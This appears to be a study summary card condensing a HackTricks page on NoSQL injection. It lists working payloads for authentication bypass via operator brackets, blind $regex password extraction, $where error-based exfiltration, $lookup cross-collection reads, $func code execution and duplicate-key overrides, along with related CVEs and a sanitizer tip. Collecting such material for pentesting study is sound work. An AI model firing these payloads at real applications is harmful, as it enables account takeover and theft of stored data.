# HackTricks: NoSQL injection payload arsenal + advanced

- **Vuln type / sub-variant:** operator injection (bracket notation), $where tautology, $regex blind extraction, $func RCE, $lookup cross-collection, error-based exfil, duplicate-key, ORM/GraphQL/Elasticsearch.
- **Target type:** PHP/Express apps (array params), login, search, any `$where`/aggregate sink, Mongoose `populate`, GraphQL resolvers.
- **Recon signal:** PHP array `parameter[arrName]=foo`; operator in URL `username[$ne]=1`.
- **Root cause:** input forwarded as an array/object into a query; string-built filters allow syntax injection.
- **Exploitation steps:**
  1. Operator bracket payloads: `username[$ne]=1&password[$ne]=1`, `[$regex]`, `[$exists]=true`, `[$nin]`.
  2. Tautology: `admin' || 'a'=='a`, `' || 1==1//`, `' || 1==1%00`.
  3. $regex length then chars: `password[$regex]=.{3}` then `password[$regex]=m.*`.
  4. $func RCE (MongoLite/Cockpit): `"user":{"$func":"var_dump"}`.
  5. $lookup (aggregate only): read another collection via `[{"$lookup":{"from":"users","pipeline":[{"$match":{"password":{"$regex":"^.*"}}}]}}]`.
  6. Error-based: `{"$where":"...; throw new Error(JSON.stringify(this));"}`; paginate with `if(this._id>'...'){throw...}`.
  7. Duplicate-key (string-built filters): inject `","username":{"$ne":""},"$comment":"x` -> last-key-wins override.
- **Bypasses used:** poison null byte + truthy to kill trailing clauses (`' || 1%00`); duplicate-key on last-key-wins parsers; moving to a less-inspected input.
- **Impact:** auth bypass, full-doc exfil, cross-collection read, RCE ($func), DoS.
- **Bounty:** n/a (references Cockpit CMS RCE, Rocket.Chat Meteor CVE-2023-28359, Mongoose CVE-2024-53900/CVE-2025-23061).
- **Lesson / pattern:** the attack surface is engine-specific; `$where` JS, `$func`, `$lookup`, duplicate-key, and ORM `populate.match` are the escalation levers. Sanitizers using regex for `$`-keys are buggy (use `startsWith('$')`).
- **Source:**
  - Title: NoSQL injection (HackTricks)
  - Author: carlospolop / HackTricks
  - URL: https://hacktricks.wiki/en/pentesting-web/nosql-injection.html
  - Date: n/a
  - Disclosed report: none
  - Raw file: `sources/nosqli/06-hacktricks-nosqli.md`
